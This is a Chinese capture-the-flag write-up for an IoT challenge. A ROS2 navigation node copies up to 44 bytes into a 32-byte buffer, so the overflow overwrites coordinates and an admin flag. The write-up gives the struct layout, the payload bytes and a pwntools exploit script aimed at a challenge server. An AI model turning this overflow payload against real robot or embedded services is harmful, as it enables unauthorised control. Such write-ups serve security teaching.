- **题目名称：** ROS2
- **题目类型：** IoT
- **题目难度：** 中等
- **出题人：**comyugetsu
- **考点：** ROS2、结构体覆盖、内存破坏
- **描述：** 实验室巡检机器人的 `/nav_cmd` 遥控接口接收十六进制字节流。只有抵达坐标 `(1337, 7331)` 并获得管理员令牌，才能打开金库。
- **flag：** 动态
- **Writeup：**

对 `nav_node` 进行逆向，可以看到如下结构：

```cpp
#pragma pack(push, 1)
struct NavContext
{
  char cmd_buf[32];
  int32_t target_x;
  int32_t target_y;
  uint32_t is_admin;
};
#pragma pack(pop)
```

`#pragma pack(1)` 取消了结构体对齐填充，因此布局如下：

| 偏移   |    大小 | 字段       |
| ------ | ------: | ---------- |
| `0x00` | 32 字节 | `cmd_buf`  |
| `0x20` |  4 字节 | `target_x` |
| `0x24` |  4 字节 | `target_y` |
| `0x28` |  4 字节 | `is_admin` |

整个结构体大小为 `44` 字节。

漏洞点在回调函数：

```cpp
NavContext ctx;
ctx.target_x = 0;
ctx.target_y = 0;
ctx.is_admin = 0;

size_t copy_len = msg->data.size();
if (copy_len > sizeof(NavContext))
{
  copy_len = sizeof(NavContext);
}

memcpy(ctx.cmd_buf, msg->data.data(), copy_len);
```

这里把最大长度错误地设置成了 `sizeof(NavContext)`，也就是 `44` 字节，而目标缓冲区 `cmd_buf` 只有 `32` 字节。因此发送 44 字节数据时，后 12 字节会依次覆盖：

```text
cmd_buf[32]
offset 32: target_x
offset 36: target_y
offset 40: is_admin
```

随后程序执行：

```cpp
if (ctx.is_admin == 0xdeadbeef)
{
  if (ctx.target_x == 1337 && ctx.target_y == 7331)
  {
    system("cat /flag > /tmp/flag_output.txt && chmod 444 /tmp/flag_output.txt");
  }
}
```

因此只要构造：

```text
target_x = 1337
target_y = 7331
is_admin = 0xdeadbeef
```

就能通过检查并读出 `/flag`。

## 构造载荷

`NavContext` 使用小端序，三个值对应：

```text
1337       -> 39 05 00 00
7331       -> a3 1c 00 00
0xdeadbeef -> ef be ad de
```

完整载荷为：

```python
payload = b"A" * 32
payload += p32(1337)
payload += p32(7331)
payload += p32(0xDEADBEEF)
```

十六进制形式：

```text
4141414141414141414141414141414141414141414141414141414141414141
39050000
a31c0000
efbeadde
```

合并后：

```text
414141414141414141414141414141414141414141414141414141414141414139050000a31c0000efbeadde
```

载荷总长度为 `44` 字节。

## EXP

```python
from pwn import *

context.log_level = "info"

host = "115.231.235.113" 
port = "30105"

payload = b"A" * 32
payload += p32(1337)
payload += p32(7331)
payload += p32(0xDEADBEEF)

io = remote(host, port)
io.recvuntil(b"below:")
io.sendline(payload.hex().encode())
print(io.recvall(timeout=3).decode())
io.close()
```

